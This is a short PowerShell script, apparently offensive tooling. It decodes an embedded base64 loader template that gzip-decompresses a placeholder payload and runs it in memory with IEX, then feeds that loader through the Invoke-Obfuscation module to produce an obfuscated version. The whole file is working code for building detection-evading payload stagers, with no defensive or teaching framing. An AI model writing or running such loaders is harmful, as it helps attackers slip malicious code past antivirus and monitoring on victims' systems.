# cso_rk.ps1 - t0 - 2026
$InvokeObfuscationFolder = "D:\tooling\Invoke-Obfuscation"

if (-not (Test-Path $InvokeObfuscationFolder -PathType Container)) {
    Write-Host "[!] Please set Invoke-Obfuscation folder, current folder doesn't exist: $InvokeObfuscationFolder"  -ForegroundColor Red
    return
}
Import-Module "$InvokeObfuscationFolder\Invoke-Obfuscation.psd1"


# https://gchq.github.io/CyberChef/#recipe=Encode_text('UTF-16LE%20(1200)')To_Base64('A-Za-z0-9%2B/%3D')&input=JHM9TmV3LU9iamVjdCBJTy5NZW1vcnlTdHJlYW0oLFtDb252ZXJ0XTo6RnJvbUJhc2U2NFN0cmluZygiJSVEQVRBJSUiKSk7SUVYIChOZXctT2JqZWN0IElPLlN0cmVhbVJlYWRlcihOZXctT2JqZWN0IElPLkNvbXByZXNzaW9uLkd6aXBTdHJlYW0oJHMsW0lPLkNvbXByZXNzaW9uLkNvbXByZXNzaW9uTW9kZV06OkRlY29tcHJlc3MpKSkuUmVhZFRvRW5kKCk7Cg&oeol=CR
$base64 = "JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgALABbAEMAbwBuAHYAZQByAHQAXQA6ADoARgByAG8AbQBCAGEAcwBlADYANABTAHQAcgBpAG4AZwAoACIAJQAlAEQAQQBUAEEAJQAlACIAKQApADsASQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABJAE8ALgBTAHQAcgBlAGEAbQBSAGUAYQBkAGUAcgAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABJAE8ALgBDAG8AbQBwAHIAZQBzAHMAaQBvAG4ALgBHAHoAaQBwAFMAdAByAGUAYQBtACgAJABzACwAWwBJAE8ALgBDAG8AbQBwAHIAZQBzAHMAaQBvAG4ALgBDAG8AbQBwAHIAZQBzAHMAaQBvAG4ATQBvAGQAZQBdADoAOgBEAGUAYwBvAG0AcAByAGUAcwBzACkAKQApAC4AUgBlAGEAZABUAG8ARQBuAGQAKAApADsACgA"
$base64 = "$base64="
$bytes = [Convert]::FromBase64String($base64)
$script = [Text.Encoding]::Unicode.GetString($bytes)
$scriptBlock = [ScriptBlock]::Create($script)

# obfuscation chain code https://1337skills.com/cheatsheets/invoke-obfuscation/
$techniques = @( "TOKEN\COMMAND\3" )
$result = $scriptBlock

foreach ($technique in $techniques)
{
    $result = Invoke-Obfuscation -ScriptBlock ([ScriptBlock]::Create($result)) -Command $technique -Quiet
    Write-Host $result
}

